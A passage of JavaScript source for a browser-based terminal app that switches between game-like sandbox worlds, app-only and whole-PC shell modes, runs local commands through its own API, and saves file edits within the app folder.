      const dObj = sandboxData.difficulty || { icon: '🟡', name: 'Normal', isRandom: false };
      const diffTxt = dObj.isRandom ? ('🎲 Random → ' + dObj.icon + ' ' + dObj.name) : (dObj.icon + ' ' + dObj.name);
      if (w === 'mystery') {
        const bonus = sandboxData.solveBonus || 5;
        status('🩸 Loaded Murder Mystery Sandbox (Seed #' + sandboxData.seed + ' · ' + diffTxt + ') — ' + sandboxData.title);
        status('Victim: ' + sandboxData.victim.name + ' · TOD: ' + sandboxData.todWindow + ' · 7 suspects · ' + sandboxData.media.length + ' evidence photos · ' + Object.keys(sandboxData.files).length + ' files.');
        status('Start with `case`, `suspects`, `ls`, or `open Evidence_Photos/01_Crime_Scene_Floorplan.png`. Accuse the killer with `accuse <name>` (+' + bonus + ' pts)! Change difficulty anytime with `difficulty <easy|normal|hard|expert|random>`.');
      } else {
        status('🔥 Loaded Drama PC Sandbox (Seed #' + sandboxData.seed + ' · ' + diffTxt + ') — ' + sandboxData.title);
        status(sandboxData.summary);
        status(Object.keys(sandboxData.files).length + ' files · ' + sandboxData.media.length + ' viewable photos (each hides a FLAG{...}) · ' + Object.keys(sandboxData.vaults).length + ' locked vaults · ' + sandboxData.flags.length + ' total flags (+1 pt each)!');
        status('Start with `cat README_START_HERE.txt`, `ls -la`, `open Pictures/CameraRoll/IMG_4801_rooftop_champagne.jpg`, or `shop` to visit The Hidden Wiki Flag Bazaar! Change difficulty anytime with `difficulty <easy|normal|hard|expert|random>`.');
      }
      paint();
    }
    syncChrome();
    return sandboxData;
  }

  function setSandboxWorld(world, opts) {
    const w = world === 'mystery' ? 'mystery' : world === 'breach' ? 'breach' : 'drama';
    loadSandboxWorld(w, w === 'breach' ? null : sandboxSeeds[w], opts);
    if (inp && !(opts && opts.noFocus)) inp.focus();
    return sandboxData;
  }

  function setSandboxDifficulty(diff, opts) {
    const norm = normalizeSandboxDiff(diff);
    if (!norm) return null;
    loadSandboxWorld(sandboxWorld, sandboxSeeds[sandboxWorld], Object.assign({}, opts, { difficulty: norm }));
    if (inp && !(opts && opts.noFocus)) inp.focus();
    return sandboxData;
  }

  /* Jump to any seed the user types or pastes: a plain number, "Seed #12345", or any text (which becomes a stable
     number, so the same words always open the same world). */
  function jumpToSeed(value) {
    const text = String(value == null ? '' : value).trim();
    if (!text) return null;
    const digits = text.replace(/[^0-9]/g, '');
    let n = digits ? parseInt(digits, 10) : 0;
    if (!n) {
      let h = 2166136261;
      for (let i = 0; i < text.length; i++) { h ^= text.charCodeAt(i); h = Math.imul(h, 16777619) >>> 0; }
      n = (h % 999999) + 1;
    }
    loadSandboxWorld(sandboxWorld, n);
    return sandboxData;
  }

  async function seedPrompt() {
    if (typeof A.prompt !== 'function') return;
    const cur = sandboxSeeds[sandboxWorld] || 0;
    const value = await A.prompt('Sandbox seed', String(cur), { title: 'Jump to a seed' });
    if (value == null) return;
    if (!String(value).trim()) return;
    await setScope('sandbox', { silent: true });
    jumpToSeed(value);
  }

  function scrambleSandbox(opts) {
    const st = sandboxStore();
    const nextSeed = (st && st.nextUniqueSeed)
      ? st.nextUniqueSeed(sandboxWorld)
      : Math.floor(100000 + Math.random() * 899999);
    return loadSandboxWorld(sandboxWorld, nextSeed, opts);
  }

  let notepad = null;
  function openNotes() {
    notepad ||= MoundShellNotepad.create({
      getHost: () => panel || wrap,
      refocus: () => inp?.focus(),
      escape: esc
    });
    return notepad.open();
  }

  async function openHiddenWikiStore() {
    try {
      if (typeof A !== 'undefined' && A && A.tor && !A.tor.on) {
        if (typeof A.tor.set === 'function') A.tor.set(true);
        else A.tor.on = true;
      }
    } catch (e) { }
    const wikiHost = (typeof A !== 'undefined' && A && A.hiddenWiki && A.hiddenWiki.host) || 'hiddenwiki.onion';
    const url = 'https://' + wikiHost + '/flag-store';
    try {
      if (typeof browserCommand === 'function') {
        await browserCommand('open ' + url);
        return '🏴 Opened The Hidden Wiki Flag Bazaar (' + url + ') in the Cyber Browser! Spend your Flag Points on forensics tools, shell themes, dark-web handles, and Practice Bank cashouts.';
      }
    } catch (e) { }
    return '🏴 Hidden Wiki Flag Bazaar URL: ' + url + ' (enable Tor & open in Cyber Desktop → Browser).';
  }

  function buildAppRoom(shId, filesObj, relParts) {
    const rShell = roomShellId(shId);
    const isWin = isWinFamily(shId);
    const built = window.TerminalPuzzles.buildCustomFileRoom({
      shell: rShell,
      files: filesObj,
      title: 'Moundshroud app',
      brief: '',
      difficulty: 'insane',
      machine: machineInfo(),
      history: () => hist.slice()
    });
    built.run('cd app');
    if (!inAppCwdFor(built)) built.run(isWin ? 'cd C:\\app' : 'cd /app');
    if (Array.isArray(relParts) && relParts.length) {
      const sub = relParts.join(isWin ? '\\' : '/');
      built.run('cd ' + sub);
    }
    if (built.cmds) {
      built.cmds.history = () => hist.map((cmd, i) => String(i + 1).padStart(5) + '  ' + cmd).join('\n');
    }
    wireBrowserCommands(built);
    return built;
  }
  function inAppCwdFor(targetRoom) {
    try {
      const v = targetRoom && targetRoom.cwdPath ? targetRoom.cwdPath() : [];
      if (Array.isArray(v)) return String(v[0] || '').toLowerCase() === 'app';
      const norm = String(v || '').replace(/^[A-Za-z]:/, '').replace(/\\/g, '/');
      return /^\/?app(?:\/|$)/i.test(norm);
    } catch (e) { return false; }
  }

  async function fetchPcShells(force) {
    try {
      const r = await fetch('/api/pcshell/shells' + (force ? '?refresh=1' : ''), { cache: 'no-store' });
      if (!r.ok) return null;
      const d = await r.json();
      if (d && Array.isArray(d.shells)) {
        pcShellsInfo = d;
        if (!pcCwd && d.homeDir) pcCwd = d.homeDir;
        renderShellSelect();
        return d;
      }
    } catch (e) { }
    return pcShellsInfo;
  }

  function setShell(nextId, opts) {
    const o = opts || {};
    const list = availableShells();
    const want = String(nextId || 'bash').toLowerCase();
    const found = list.find(s => s.id === want);
    if (!found) return false;
    const changed = shellType !== found.id;
    shellType = found.id;
    try { localStorage.setItem(SHELL_KEY, shellType); } catch (e) { }
    helpShellObject = null;
    commandCache = { room: null, text: '' };
    if (room && window.TerminalPuzzles && window.TerminalPuzzles.buildCustomFileRoom) {
      const curParts = cwdParts();
      const curFiles = flat(room.snapshot().tree).files;
      try {
        if (scopeMode === 'sandbox') {
          sandboxRoom = buildSandboxRoom(shellType, curFiles, curParts);
          room = sandboxRoom;
        } else {
          room = buildAppRoom(shellType, curFiles, curParts);
          appRoomBackup = room;
        }
        snapshot = flat(room.snapshot().tree);
      } catch (e) {
        status('Could not switch room to ' + found.name + ': ' + String(e && e.message || e));
      }
    }
    if (changed && !o.silent) {
      const where = scopeMode === 'pc' ? (pcCwd || (pcShellsInfo && pcShellsInfo.homeDir) || 'your PC')
        : scopeMode === 'sandbox' ? (isWinFamily() ? 'C:\\' + (sandboxWorld === 'mystery' ? 'case' : 'sandbox') : '~/' + (sandboxWorld === 'mystery' ? 'case' : 'sandbox'))
        : (isWinFamily() ? 'C:\\app' : '~/app');
      const modeName = scopeMode === 'pc' ? 'Whole PC' : scopeMode === 'sandbox' ? 'Sandbox' : 'App only';
      status('Switched to ' + (found.icon ? found.icon + ' ' : '') + found.name + ' (' + modeName + ' · ' + where + ')' +
        (scopeMode === 'pc' && found.available === false ? ' — not installed on this PC' : ''));
      paint();
    }
    syncChrome();
    if (inp && !o.noFocus) inp.focus();
    return true;
  }

  async function setScope(nextScope, opts) {
    const o = opts || {};
    const want = nextScope === 'pc' ? 'pc' : nextScope === 'sandbox' ? 'sandbox' : 'app';
    if (want === scopeMode && !o.force) { syncChrome(); return scopeMode; }
    /* preserve app room when leaving App mode */
    if (scopeMode === 'app' && room) appRoomBackup = room;
    if (want === 'pc') {
      leaveActiveBreach();
      if (!pcShellsInfo) await fetchPcShells(false);
      if (!pcCwd) pcCwd = (pcShellsInfo && (pcShellsInfo.homeDir || pcShellsInfo.appDir)) || '';
      scopeMode = 'pc';
      pcUpdateSeq = -1;
      if (watchUpdates.pc) syncFromDisk();
      if (!o.silent) {
        const meta = shellMeta();
        status('Switched to 🖥 Whole PC mode (' + meta.name + (pcCwd ? ' · ' + pcCwd : '') + ') — commands now run directly on your PC. PC updates: ' + (watchUpdates.pc ? 'ON' : 'OFF') + ' (toggle in toolbar or `updates on|off`).');
        status('MoundShell commands (help, app, browser, tor, vpn, virus, updates, /chat, /code) still work here. Breaching commands live in 🏝 Sandbox → ⚔️ Breaching Sandbox.');
        if (meta.available === false) status('Note: ' + meta.name + ' is not installed on this PC — pick another shell from the dropdown.');
        paint();
      }
    } else if (want === 'sandbox') {
      if (pcBusy) killPcCommand();
      scopeMode = 'sandbox';
      if (!sandboxData || !sandboxRoom) {
        loadSandboxWorld(sandboxWorld, sandboxWorld === 'breach' ? null : sandboxSeeds[sandboxWorld], { silent: o.silent });
      } else {
        /* ensure sandboxRoom matches current shell family */
        const curFiles = flat(sandboxRoom.snapshot().tree).files;
        sandboxRoom = buildSandboxRoom(shellType, curFiles, []);
        room = sandboxRoom;
        snapshot = flat(room.snapshot().tree);
        if (!o.silent) {
          const meta = shellMeta();
          if (sandboxWorld === 'breach') {
            status('Switched to 🏝 Sandbox mode (' + meta.name + ' · ⚔️ Breaching Sandbox).');
            status('Run `breach`, `targets`, `range`, `guide`, `paths`, `juice`, or `solve FLAG{...}` safely here.');
          } else {
            status('Switched to 🏝 Sandbox mode (' + meta.name + ' · ' + (sandboxData ? sandboxData.title : 'Sandbox PC') + ' · Seed #' + (sandboxSeeds[sandboxWorld] || 0) + ').');
            status('All commands in every shell, photo viewer (`open <photo>`), vaults (`unlock`), and `flag FLAG{...}` work here — nothing touches real disk!');
          }
          paint();
        }
      }
    } else {
      leaveActiveBreach();
      if (pcBusy) killPcCommand();
      scopeMode = 'app';
      if (appRoomBackup) {
        room = appRoomBackup;
        snapshot = flat(room.snapshot().tree);
      }
      if (watchUpdates.app) syncFromDisk();
      if (!o.silent) {
        const meta = shellMeta();
        status('Switched to 📦 App only mode (' + meta.name + ' · only this app is mounted · App changes: ' + (watchUpdates.app ? 'ON' : 'OFF') + ', toggle in toolbar or `updates on|off`).');
        paint();
      }
    }
    commandCache = { room: null, text: '' };
    syncChrome();
    if (inp && !o.noFocus) inp.focus();
    return scopeMode;
  }

  /* one real command on this PC, in one named shell */
  async function pcExec(shell, line) {
    const r = await fetch('/api/pcshell/exec', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ sessionId: pcSessionId, shell, command: line, cwd: pcCwd || undefined })
    });
    const d = await r.json().catch(() => ({ ok: false, output: 'shell: no reply from the PC shell server.' }));
    if (d && d.cwd) pcCwd = d.cwd;
    return d || { ok: false, output: '' };
  }

  async function pcRequest(endpoint, body, keepalive = false) {
    const response = await fetch('/api/pcshell/' + endpoint, {
      method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body), keepalive
    });
    return response.json();
  }

  async function pcTools() {
    const shell = shellType === 'all' ? 'powershell' : shellType;
    const result = await pcRequest('tools', { shell, sessionId: pcSessionId });
    const rows = result.wsl
      ? ['WSL uses tools installed in the current Linux distribution. Run command -v NAME to locate one.']
      : (result.tools || []).map(({ name, path, source }) => name.padEnd(8) + source + (path ? ' · ' + path : ''));
    if ((result.tools || []).some(tool => tool.name === 'sqlite3' && !tool.path)) rows.push('SQLite is optional. Type help sqlite3 for setup.');
    return rows.concat(['', 'pcdiag help    Windows diagnostics', 'interactive    open the interactive Windows terminal',
      'toolkit        list Cyber Toolkit commands']).join('\n');
  }

  let interactiveDialog = null;
  let terminalAssets = null;
  function loadTerminalAssets() {
    if (!terminalAssets) {
      const load = (tag, file) => new Promise((resolve, reject) => {
        const node = document.createElement(tag);
        const url = '/api/pcshell/terminal-assets/' + file;
        if (tag === 'link') { node.rel = 'stylesheet'; node.href = url; }
        else node.src = url;
        node.onload = resolve;
        node.onerror = () => { node.remove(); reject(new Error('Interactive terminal assets are missing. Run npm ci --omit=dev --prefix desktop from the app folder.')); };
        document.head.append(node);
      });
      terminalAssets = Promise.all([
        load('link', 'xterm.css'),
        (window.Terminal ? Promise.resolve() : load('script', 'xterm.js')).then(() => window.FitAddon ? null : load('script', 'fit.js'))
      ]).catch(error => { terminalAssets = null; throw error; });
    }
    return terminalAssets;
  }

  async function openInteractive() {
    if (interactiveDialog) return '';
    const opener = document.activeElement;
    await loadTerminalAssets();
    if (scopeMode !== 'pc' || !wrap) return '';
    const dialog = document.createElement('dialog');
    dialog.setAttribute('aria-label', 'MoundShell interactive terminal');
    dialog.style.cssText = 'width:min(960px,92vw);max-width:92vw;padding:12px;color:#e4eef8;background:#0d1520;border:1px solid #42566d;border-radius:8px';
    dialog.innerHTML = '<div class="row" style="justify-content:space-between;align-items:center;margin-bottom:8px">' +
      '<strong>Interactive terminal · Whole-PC</strong><button type="button">Close</button></div>' +
      '<div style="height:min(62vh,620px);overflow:hidden"></div>';
    const host = dialog.lastElementChild;
    dialog.querySelector('button').onclick = () => dialog.close();
    document.body.append(dialog);
    interactiveDialog = dialog;
    const terminal = new window.Terminal({ cursorBlink: true, scrollback: 2000, theme: { background: '#0d1520', foreground: '#e4eef8' } });
    const fit = new window.FitAddon.FitAddon();
    terminal.loadAddon(fit);
    let id, closed = false, sendQueue = Promise.resolve();
    const send = (action, fields) => pcRequest('terminal', { id, action, ...fields });
    const observer = new ResizeObserver(() => fit.fit());
    const finish = () => {
      if (closed) return;
      closed = true;
      if (id) pcRequest('terminal', { id, action: 'close' }, true).catch(() => {});
      observer.disconnect();
      terminal.dispose();
      dialog.remove();
      interactiveDialog = null;
      if (opener && opener.isConnected) opener.focus();
      window.removeEventListener('pagehide', finish);
    };
    dialog.addEventListener('close', finish, { once: true });
    dialog.addEventListener('cancel', event => event.preventDefault());
    window.addEventListener('pagehide', finish, { once: true });
    try {
      dialog.showModal();
      terminal.open(host);
      fit.fit();
      const started = await pcRequest('terminal', { action: 'start', shell: shellType, sessionId: pcSessionId, cwd: pcCwd, cols: terminal.cols, rows: terminal.rows });
      if (!started.ok) throw new Error(started.error);
      id = started.id;
      if (closed) { await send('close'); return ''; }
      observer.observe(host);
      terminal.onResize(({ cols, rows }) => send('resize', { cols, rows }).catch(() => {}));
      terminal.onData(data => {
        for (let offset = 0; offset < data.length; offset += 8192) {
          const chunk = data.slice(offset, offset + 8192);
          sendQueue = sendQueue.then(() => closed || !id ? null : send('input', { data: chunk })).catch(() => {});
        }
      });
      terminal.focus();
    } catch (error) {
      finish();
      throw error;
    }
    (async () => {
      while (!closed) {
        const result = await send('poll');
        if (closed) break;
        if (!result.ok) throw new Error(result.error);
        if (result.truncated) terminal.writeln('\r\n[Earlier output was truncated]');
        if (result.output) await new Promise(resolve => terminal.write(result.output, resolve));
        if (result.exit) { id = null; terminal.writeln('\r\n[Shell exited with code ' + result.exit.exitCode + ']'); break; }
      }
    })().catch(error => { if (!closed) terminal.writeln('\r\n[Interactive terminal disconnected: ' + String(error.message).replace(/[\x00-\x1f\x7f]/g, '') + ']'); });
    return '';
  }
  /* a shell's own way of saying "that is not a command here" */
  const NOT_A_COMMAND = {
    powershell: /is not recognized as the name of a cmdlet|CommandNotFoundException|term '[^']*' is not recognized|Parameter cannot be processed|A parameter cannot be found|ParameterBindingException/i,
    cmd: /is not recognized as an internal or external command/i,
    bash: /command not found|: not found$/m,
    zsh: /command not found/i
  };
  /* The combined shell, on the real PC: run the line in the first shell that understands it — PowerShell (which also
     answers dir, ls, cd and the common CMD tools), then Command Prompt, then Bash/WSL. The first shell's error is kept
     if none of them knows the command, so the message names the shell you actually typed into. */
  /* Commands whose home is a POSIX shell: these are tried in Bash first on the real PC, because `ls -la` is not a
     PowerShell parameter problem the user wants to read, and `grep -rn` is not a cmdlet. */
  const UNIX_HEADS = new Set(['ls', 'cat', 'grep', 'egrep', 'fgrep', 'rg', 'find', 'head', 'tail', 'sed', 'awk', 'cut', 'tr',
    'sort', 'uniq', 'wc', 'nl', 'tac', 'paste', 'chmod', 'chown', 'chgrp', 'du', 'df', 'tree', 'nano', 'vi', 'vim', 'which',
    'man', 'sudo', 'apt', 'apt-get', 'ip', 'ss', 'dig', 'host', 'lsof', 'ps', 'kill', 'pgrep', 'pkill', 'touch', 'rmdir', 'ln',
    'stat', 'file', 'rev', 'xxd', 'strings', 'diff', 'cmp', 'make', 'gcc', 'python', 'python3', 'node', 'npm', 'git', 'ssh',
    'scp', 'rsync', 'systemctl', 'journalctl', 'crontab', 'env', 'printenv', 'export', 'alias', 'bash', 'sh']);
  async function runPcCombined(line) {
    const installed = new Set(((pcShellsInfo && pcShellsInfo.shells) || []).filter(s => s && s.available !== false).map(s => String(s.id || '').toLowerCase()));
    const head = String(line || '').trim().split(/\s+/)[0].toLowerCase().replace(/^(?:\.{0,2}\/)/, '');
    const order = (UNIX_HEADS.has(head) || /^-\.|^-[a-z]+$/.test(head) ? ['bash', 'zsh', 'sh', 'powershell', 'cmd'] : ['powershell', 'cmd', 'bash', 'zsh', 'sh'])
      .filter(id => !installed.size || installed.has(id));
    let first = null;
    for (const shell of order) {
      let d;
      try { d = await pcExec(shell, line); } catch (e) { return shell + ': ' + String(e && e.message || e); }
      const text = String(d && d.output != null ? d.output : (d && d.error ? d.error : ''));
      const unknown = d && d.ok === false && !text ? false : NOT_A_COMMAND[shell] ? NOT_A_COMMAND[shell].test(text) : false;
      if (!first) first = text;
      if (!unknown) return text;
    }
    return first != null && first !== '' ? first : 'shell: no shell on this PC could run that line.';
  }
  async function runPcCommand(line) {
    pcBusy = true;
    try {
      if (String(shellType).toLowerCase() === 'all') return await runPcCombined(line);
      const d = await pcExec(shellType, line);
      return String(d && d.output != null ? d.output : (d && d.error ? d.error : ''));
    } catch (e) {
      return shellType + ': ' + String(e && e.message || e);
    } finally {
      pcBusy = false;
    }
  }

  function killPcCommand() {
    if (!pcBusy) return false;
    pcBusy = false;
    try {
      fetch('/api/pcshell/kill', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId: pcSessionId })
      }).catch(() => { });
    } catch (e) { }
    say('^C');
    paint();
    if (promptEl) promptEl.textContent = promptText();
    return true;
  }

  /* the whole in-memory tree as flat paths, so a command can be diffed against what was there before it */
  function flat(tree) {
    const files = {}, dirs = [];
    const walk = (node, path) => {
      for (const k of Object.keys(node)) {
        const p = path ? path + '/' + k : k;
        const v = node[k];
        if (v && typeof v === 'object' && !('text' in v)) { dirs.push(p); walk(v, p); }
        else files[p] = v && typeof v === 'object' ? String(v.text == null ? '' : v.text) : String(v == null ? '' : v);
      }
    };
    walk(tree || {}, '');
    return { files, dirs };
  }

  async function post(what, body) {
    try {
      const r = await fetch(API + what, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
      return await r.json().catch(() => ({ error: 'no reply from the app' }));
    } catch (e) { return { error: String(e && e.message || e) }; }
  }

  const strip = rel => rel.startsWith(PREFIX) ? rel.slice(PREFIX.length) : rel;
  const fmtBytes = n => !n ? '0 B' : n < 1024 ? n + ' B' : n < 1048576 ? Math.round(n / 1024) + ' KB' : (n / 1048576).toFixed(n < 10485760 ? 1 : 0) + ' MB';

  /* A command that changes a file changes the app itself (persist() writes it back through /api/appedit/shellwrite,
     which accepts only paths inside the app). The overlay below is only for what the server refuses, plus git's own
     checkout and pull, which live in the Repositories store rather than on disk. */
  const OVERLAY_KEY = 'aeshell_overlay_v1';
  function readOverlay() {
    try {
      const raw = localStorage.getItem(OVERLAY_KEY);
      const data = raw ? JSON.parse(raw) : null;
      return data && typeof data === 'object'
        ? { files: data.files || {}, removed: Array.isArray(data.removed) ? data.removed : [], written: Array.isArray(data.written) ? data.written : [], deleted: Array.isArray(data.deleted) ? data.deleted : [] }
        : { files: {}, removed: [], written: [], deleted: [] };
    } catch (e) { return { files: {}, removed: [], written: [], deleted: [] }; }
  }
  function writeOverlay(overlay) {
    try { localStorage.setItem(OVERLAY_KEY, JSON.stringify(overlay)); } catch (e) { /* private mode: keep it in memory only */ }
  }
  function clearOverlay() {
    try { localStorage.removeItem(OVERLAY_KEY); } catch (e) { /* nothing to clear */ }
  }
  /* files: refused changes kept here · removed: refused removals · written: files this shell saved to disk ·
     deleted: files this shell removed from disk. The last two are markers git reads, not a copy of the content. */
  let overlay = { files: {}, removed: [], written: [], deleted: [] };

  /* files changed in this browser win over what is on disk, so a local edit is never silently replaced */
  function applyOverlay(files) {
    for (const [rel, text] of Object.entries(overlay.files)) files[PREFIX + rel] = text;
    for (const rel of overlay.removed) delete files[PREFIX + rel];
    return files;
  }

  /* A file a command changes is the app's own file: the change goes back through /api/appedit/shellwrite, which takes
     a path only inside the app (web, lib, tests, scripts, desktop, docs, agent, or one of its top-level files) and never
     anything outside it. A path it refuses, or a page served without that endpoint, keeps the change in this browser's
     overlay as before — and says so. */
  function persist(before, after) {
    /* only paths under ~/app are the app: anything the shell made outside it is reported and never written */
    const real = p => String(p).startsWith(PREFIX) && !strip(p).split('/').some(x => !x || x === '.' || x === '..');
    const created = [], saved = [], removed = [], folders = [], outer = [];
    for (const [p, text] of Object.entries(after.files)) {
      if (!(p in before.files)) (real(p) ? created : outer).push(p);
      else if (before.files[p] !== text) (real(p) ? saved : outer).push(p);
    }
    for (const p of Object.keys(before.files)) if (!(p in after.files)) (real(p) ? removed : outer).push(p);
    for (const d of after.dirs) if (!before.dirs.includes(d) && real(d)) folders.push(d);
    for (const p of outer) status(strip(p) + ': outside ~/app — nothing was written');
    if (!created.length && !saved.length && !removed.length && !folders.length) return Promise.resolve(0);

    const put = rel => {
      overlay.files[rel] = after.files[PREFIX + rel];
      overlay.removed = overlay.removed.filter(x => x !== rel);
      overlay.written = overlay.written.filter(x => x !== rel);
      overlay.deleted = overlay.deleted.filter(x => x !== rel);
    };
    const drop = rel => {
      delete overlay.files[rel];
      if (!overlay.removed.includes(rel)) overlay.removed.push(rel);
      overlay.written = overlay.written.filter(x => x !== rel);
      if (!overlay.deleted.includes(rel)) overlay.deleted.push(rel);
    };
    const browserOnly = () => {
      for (const p of created.concat(saved)) put(strip(p));
      for (const p of removed) drop(strip(p));
      for (const d of folders) status('folder ' + strip(d) + '/');
      for (const p of created) status('created ' + strip(p) + ' (this browser only)');
      for (const p of saved) status('saved ' + strip(p) + ' (this browser only)');
      for (const p of removed) status('removed ' + strip(p) + ' (this browser only)');
      writeOverlay(overlay);
      status('your copy — the app\'s own files are unchanged');
      return 0;
    };

    return post('shellwrite', {
      save: created.concat(saved).map(p => ({ rel: strip(p), text: after.files[p] })),
      remove: removed.map(strip),
      mkdir: folders.map(strip)
    }).then(r => {
      if (!r || r.error || !Array.isArray(r.saved)) return browserOnly();
      /* the change on disk is this shell's own write: keep the disk watcher quiet while its idea catches up */
      quietUntil = Date.now() + 4000;
      const made = new Set(r.created || []), took = new Set(r.removed || []);
      /* the content is on disk now, so only the fact that this shell changed the file is kept */
      for (const rel of r.saved) {
        delete overlay.files[rel];
        overlay.removed = overlay.removed.filter(x => x !== rel);
        overlay.deleted = overlay.deleted.filter(x => x !== rel);
        if (!overlay.written.includes(rel)) overlay.written.push(rel);
      }
      for (const rel of took) {
        delete overlay.files[rel];
        overlay.removed = overlay.removed.filter(x => x !== rel);
        overlay.written = overlay.written.filter(x => x !== rel);
        if (!overlay.deleted.includes(rel)) overlay.deleted.push(rel);
      }
      for (const rel of r.saved) status((made.has(rel) ? 'created ' : 'saved ') + rel);
      for (const rel of took) status('removed ' + rel);
      for (const rel of (r.folders || [])) status('folder ' + rel + '/');
      for (const f of (r.refused || [])) {
        const rel = String((f && f.rel) || '');
        if (!rel) continue;
        const key = PREFIX + rel, isFile = (key in after.files) || (key in before.files);
        if (key in after.files) put(rel); else if (key in before.files) drop(rel);
        status(rel + ': ' + String((f && f.why) || 'cannot be written from here') + (isFile ? ' — kept in this browser only' : ''));
      }
      writeOverlay(overlay);
      /* the receipt carries the new state, so the disk watcher needs no second request to catch up */
      for (const rel of (r.removed || [])) known.delete(rel);
      for (const rel of Object.keys(r.at || {})) known.set(rel, Number(r.at[rel]) || 0);
      if (r.sig) sig = r.sig;
      return r.saved.length + took.size;
    }).catch(() => browserOnly());
  }

  /* what this browser can honestly say about the machine it is running on (never sent anywhere) */
  function machineInfo() {
    const uaData = navigator.userAgentData || null;
    const platform = (uaData && uaData.platform) || navigator.platform || 'this browser';
    const isArm = /arm|aarch64/i.test(navigator.userAgent);
    const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection || null;
    let tz = '';
    try { tz = Intl.DateTimeFormat().resolvedOptions().timeZone || ''; } catch (e) { tz = ''; }
    return {
      hostname: 'this-browser', user: 'you', arch: isArm ? 'aarch64' : 'x86_64', os: platform,
      platform, browser: String(navigator.userAgent || '').slice(0, 120),
      cores: navigator.hardwareConcurrency || 4, memoryMb: navigator.deviceMemory ? navigator.deviceMemory * 1024 : 0,
      language: navigator.language || '', timezone: tz, online: !!navigator.onLine,
      screen: (window.screen ? screen.width + 'x' + screen.height : ''),
      connection: conn && conn.effectiveType ? conn.effectiveType : (navigator.onLine ? 'connected' : 'offline'),
      ip: '127.0.0.1', mac: '00:00:00:00:00:00'
    };
  }

  /* ---- file contents, a batch at a time ---------------------------------------------------------------------- */
  async function loadRels(rels) {
    const want = rels.filter(rel => pending.has(rel) && !overlay.files[rel] && !overlay.removed.includes(rel));
    for (const rel of rels) if (!want.includes(rel)) pending.delete(rel);
    if (!want.length) return 0;
    const r = await post('shellfiles', { files: want });
    if (!r || r.error || !r.files) return 0;
    const incoming = {};
    let got = 0;
    for (const [rel, text] of Object.entries(r.files)) {
      pending.delete(rel);
      const key = PREFIX + rel;
      if (snapshot.files[key] === text) continue;
      incoming[key] = text;
      got++;
    }
    if (got) {
      room.applyFiles(incoming, []);
      snapshot = flat(room.snapshot().tree);
    }
    return got;
  }

  /* the rest of the app, smallest files first, a couple of megabytes at a time, never while a command is running */
  async function preloadAll() {
    if (preloading || !room) return;
    preloading = true;
    try {
      while (pending.size) {
        if (busy) { await sleep(150); continue; }
        const batch = [];
        let bytes = 0, blocked = true;
        for (const [rel, entry] of pending) {
          if (entry.size > 4 * 1024 * 1024) continue;   /* a huge library loads when it is asked for */
          blocked = false;
          batch.push(rel);
          bytes += entry.size;
          if (batch.length >= 60 || bytes > 1.5e6) break;
        }
        if (blocked) break;
        await loadRels(batch);
        await sleep(0);
      }
    } finally { preloading = false; }
  }

  const appDirs = new Set();
  const RESCAN = /\b(?:grep|egrep|fgrep|rg|ag|ack)\b[^|;&]*\s-[A-Za-z]*[rR]|\b(?:find|mdfind|du|tar|zip|wc|ls)\b[^|;&]*\s-[A-Za-z]*[rR]|\bmdfind\b|\b(?:get-childitem|gci|select-string|sls)\b[^|;&]*\s-r(?:ecurse)?\b|\b(?:dir|findstr)\b[^|;&]*\s\/s\b/i;
  /* before a command runs, make sure the files it will read are actually here (a batch may still be on its way) */
  async function ensureLoaded(line) {
    if (!pending.size || !room) return;
    const text = String(line);
    const tokens = text.split(/[\s|;&<>()"'`=]+/)
      .map(t => t.replace(/\\/g, '/').replace(/^[A-Za-z]:\/?/, '').replace(/^\.?\/+/, '').replace(/^app\//i, '').replace(/\/+$/, ''))
      .filter(Boolean);
    const wanted = new Set();
    /* a file named outright is always fetched, whichever other part of the line asks for a whole tree */
    for (const t of tokens) if (pending.has(t)) wanted.add(t);
    if (RESCAN.test(text)) {
      /* whole-tree reads: every file under the deepest folder the command names (`grep -r x web/vendor`), or all of it */
      let base = '';
      for (const t of tokens) if (appDirs.has(t) && t.length > base.length) base = t;
      const prefix = base ? base + '/' : '';
      for (const rel of pending.keys()) if (!prefix || rel.startsWith(prefix)) wanted.add(rel);
    }
    if (!wanted.size) return;
    const list = [...wanted];
    const slow = list.length > 40;
    if (slow) { status('reading ' + list.length + ' file' + (list.length === 1 ? '' : 's') + '…'); paint(); }
    for (let i = 0; i < list.length; i += 25) await loadRels(list.slice(i, i + 25));
    if (slow) {
      /* drop the "reading …" line again: the command's own output follows it */
      const message = '  · reading ' + list.length + ' file' + (list.length === 1 ? '' : 's') + '…';
      const at = lines.findIndex(line => line.t === message);
      if (at >= 0) lines.splice(at, 1);
      paint();
    }
  }

  /* ---- git, against the repository store --------------------------------------------------------------------- */
  /* These are not pretend commands: init, add, commit, push, log, branch, remote and diff work on this app's files and
     write into the store that https://moundhub.com shows in the Browser, so a commit made here is waiting there (and
     `git push` records the push).
     `git add -A` stages what this shell has changed (or, once a repository has commits, everything that differs from
     its newest commit): it never tries to stage the whole app, which is far too much for one commit. */
  const repoStore = () => (typeof window.RepoStore !== 'undefined' ? window.RepoStore : null);

  function argvOf(line) {
    const out = [], re = /"([^"]*)"|'([^']*)'|(\S+)/g;
    let m;
    while ((m = re.exec(String(line)))) out.push(m[1] != null ? m[1] : m[2] != null ? m[2] : m[3]);
    return out;
  }
  const cwdRel = () => cwdParts().join('/');
  /* a language command's redirect writes into the shell's own tree (the same writer the range's downloads use) */
  function writeShellFile(path, text, append) {
    if (!room || !room.applyFiles) return false;
    const rel = normRel(path);
    if (!rel) return false;
    const before = snapshot;
    let body = String(text == null ? '' : text);
    if (append) {
      const cur = snapshot && snapshot.files ? snapshot.files[PREFIX + rel] : null;
      body = (cur == null ? '' : String(cur)) + body;
    }
    room.applyFiles({ [PREFIX + rel]: body }, []);
    snapshot = flat(room.snapshot().tree);
    try { persist(before, snapshot); } catch (e) { }
    return true;
  }
  function normRel(p) {
    let s = String(p == null ? '' : p).replace(/\\/g, '/').trim();
    if (!s || s === '.' || s === './') return '';
    s = s.replace(/^app\//, '').replace(/^\.\//, '').replace(/^\/+/, '');
    const base = cwdRel();
    if (base && !/^\.\.(~|\/)/.test(s) && !s.startsWith('../')) s = base + '/' + s;
    const parts = [];
